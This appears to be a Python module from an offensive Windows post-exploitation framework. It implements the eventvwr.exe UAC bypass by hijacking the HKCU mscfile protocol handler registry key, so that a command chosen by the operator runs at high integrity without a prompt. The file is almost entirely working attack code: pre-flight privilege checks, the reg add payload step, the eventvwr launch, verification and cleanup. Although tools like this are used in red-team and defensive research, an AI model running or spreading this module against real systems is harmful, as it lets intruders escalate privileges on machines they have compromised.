"""
winxploit.modules.escalation.uac.eventvwr - Event Viewer UAC Bypass
=====================================================================

Bypasses UAC by abusing the ``eventvwr.exe`` auto-elevated binary.

``eventvwr.exe`` (Event Viewer) is a Microsoft-signed binary that
auto-elevates.  It attempts to open ``mmc.exe`` via the ``mscfile``
protocol handler by querying
``HKCU\\Software\\Classes\\mscfile\\Shell\\Open\\command``.

Since HKCU takes precedence over HKCR, an attacker can hijack this
key to redirect execution to an arbitrary command which will run with
**high integrity**.

Attack flow:
    1. Create ``HKCU\\Software\\Classes\\mscfile\\Shell\\Open\\command``
       with the payload as the ``(Default)`` value.
    2. Launch ``eventvwr.exe``.
    3. ``eventvwr.exe`` reads the hijacked mscfile handler and executes
       the payload as high integrity.
    4. Cleanup: delete the registry keys.

Prerequisites:
    - User must be in the local Administrators group.
    - Current integrity level must be Medium.
    - UAC not set to Always Notify (level 2).

Compatible OS: Windows 10, Windows 11

MITRE ATT&CK: T1548.002 (Abuse Elevation Control Mechanism:
               Bypass User Account Control)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_REG_KEY = r"HKCU\Software\Classes\mscfile\Shell\Open\command"

# Multi-locale integrity level patterns for whoami /groups output
_HIGH_INTEGRITY = (
    "high mandatory level",
    "hohe verbindlichkeitsstufe",
    "niveau obligatoire élevé",
    "nivel obligatorio alto",
)
_MEDIUM_INTEGRITY = (
    "medium mandatory level",
    "mittlere verbindlichkeitsstufe",
    "niveau obligatoire moyen",
    "nivel obligatorio medio",
)
_SYSTEM_INTEGRITY = (
    "system mandatory level",
    "systemverbindlichkeitsstufe",
    "niveau obligatoire système",
    "nivel obligatorio del sistema",
)


class EventVwrBypass(BaseModule):
    """Bypass UAC using ``eventvwr.exe`` mscfile protocol handler hijack
    to execute a command with high integrity.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/uac/eventvwr"
    description = (
        "UAC bypass via eventvwr.exe mscfile protocol handler hijack "
        "(high integrity execution without UAC prompt)"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1548/002/",
        "https://enigma0x3.net/2016/08/15/fileless-uac-bypass-using-eventvwr-exe-and-registry-hijacking/",
    ]
    mitre_attack = ["T1548.002"]
    target_os = ["Windows 10", "Windows 11"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Registry key creation under HKCU\\Software\\Classes\\mscfile",
        "Process creation (eventvwr.exe, payload)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    _registry_created: bool

    def __init__(self) -> None:
        self._registry_created = False
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute with high integrity",
            option_type=OptionType.STRING,
            required=True,
            default="cmd.exe /c whoami > C:\\Windows\\Temp\\uac_bypass.txt",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for the eventvwr UAC bypass."""
        try:
            checks_passed, details = await self._preflight_checks(session)
            if not checks_passed:
                return CheckResult.not_vulnerable(details=details)

            # eventvwr bypass was patched in newer Windows 10/11 builds.
            # Query build number and warn if build >= 19041 (may not work).
            stdout, _, rc = await self._exec(
                session,
                'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" '
                '/v CurrentBuildNumber',
            )
            if rc == 0 and stdout:
                match = re.search(r"CurrentBuildNumber\s+REG_SZ\s+(\d+)", stdout)
                if match:
                    build = int(match.group(1))
                    if build >= 19041:
                        details += (
                            f" | WARNING: build {build} >= 19041, "
                            f"eventvwr bypass may not work"
                        )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=details,
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the eventvwr UAC bypass."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  UAC Bypass -- eventvwr.exe")
        output_lines.append("=" * 70)
        output_lines.append("")

        command = sanitize_command_arg(self.get_option("COMMAND"))

        try:
            # Pre-flight
            output_lines.append("[*] Running pre-flight checks ...")
            passed, details = await self._preflight_checks(session)
            if not passed:
                return ModuleResult.failure(
                    error=f"Pre-flight check failed: {details}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] {details}")
            output_lines.append("")

            # Step 1: Create registry key with payload
            output_lines.append("[*] Setting up mscfile protocol handler hijack ...")
            output_lines.append(f"[*] Registry key: {_REG_KEY}")
            output_lines.append(f"[*] Payload: {command}")

            # Set (Default) value to payload
            _, stderr, rc = await self._exec(
                session,
                f'reg add "{_REG_KEY}" /ve /t REG_SZ /d "{command}" /f',
            )
            if rc != 0:
                return ModuleResult.failure(
                    error=f"Failed to set registry default value: {stderr.strip()}",
                    output="\n".join(output_lines),
                )

            self._registry_created = True
            output_lines.append("[+] Registry key configured")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=_REG_KEY,
                    action=ArtifactAction.CREATED,
                    cleanup_command=r'reg delete "HKCU\Software\Classes\mscfile" /f',
                    description="mscfile protocol handler hijack for UAC bypass",
                )
            )
            output_lines.append("")

            # Step 2: Launch eventvwr.exe
            output_lines.append("[*] Launching eventvwr.exe (auto-elevated) ...")
            stdout, stderr, rc = await self._exec(
                session,
                "cmd.exe /c start /b eventvwr.exe",
            )

            # Wait for execution
            await self._exec(session, "ping -n 3 127.0.0.1 >nul")

            output_lines.append("[+] eventvwr.exe launched")
            output_lines.append(
                "[+] Payload should execute with high integrity"
            )
            output_lines.append("")

            # Step 3: Verify
            if "uac_bypass.txt" in command:
                stdout, _, rc = await self._exec(
                    session,
                    "type C:\\Windows\\Temp\\uac_bypass.txt 2>nul",
                )
                if rc == 0 and stdout.strip():
                    output_lines.append(
                        f"[+] Verification: command ran as {stdout.strip()}"
                    )
                else:
                    output_lines.append(
                        "[*] Verification file not found (payload may still be executing)"
                    )
            else:
                output_lines.append(
                    "[*] No automatic verification available for custom commands"
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"EventVwr bypass execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  UAC BYPASS COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "bypass_method": "eventvwr",
                "registry_key": _REG_KEY,
                "command": command,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1548.002"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the mscfile registry hijack."""
        if self._registry_created:
            _, _, rc = await self._exec(
                session,
                r'reg delete "HKCU\Software\Classes\mscfile" /f',
            )
            return rc == 0
        return True

    # ======================================================================
    # Pre-flight checks
    # ======================================================================

    async def _preflight_checks(
        self, session: Any
    ) -> tuple[bool, str]:
        """Run standard UAC bypass pre-flight checks."""
        # Check 1: Administrators group
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0 or not stdout:
            return False, "Unable to enumerate group membership"

        if "S-1-5-32-544" not in stdout:
            return False, "Current user is not in the local Administrators group"

        # Check 2: Integrity level
        lower = stdout.lower()
        if any(kw in lower for kw in _HIGH_INTEGRITY):
            return False, "Already running with High integrity"
        if any(kw in lower for kw in _SYSTEM_INTEGRITY):
            return False, "Already running as SYSTEM"

        integrity = "Medium" if any(kw in lower for kw in _MEDIUM_INTEGRITY) else "Unknown"

        # Check 3: UAC consent level
        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\'
            'Policies\\System" /v ConsentPromptBehaviorAdmin',
        )
        consent_level = -1
        if rc == 0 and stdout:
            match = re.search(r"ConsentPromptBehaviorAdmin\s+REG_DWORD\s+0x(\w+)", stdout)
            if match:
                consent_level = int(match.group(1), 16)

        if consent_level == 2:
            return False, "ConsentPromptBehaviorAdmin=2 (Always Notify)"

        # Check 4: OS version
        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" /v ProductName',
        )
        os_name = ""
        if rc == 0 and stdout:
            match = re.search(r"ProductName\s+REG_SZ\s+(.+)", stdout)
            if match:
                os_name = match.group(1).strip()

        details = (
            f"Prerequisites met: Administrators member, "
            f"{integrity} integrity, consent_level={consent_level}"
        )
        if os_name:
            details += f", OS={os_name}"

        return True, details

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
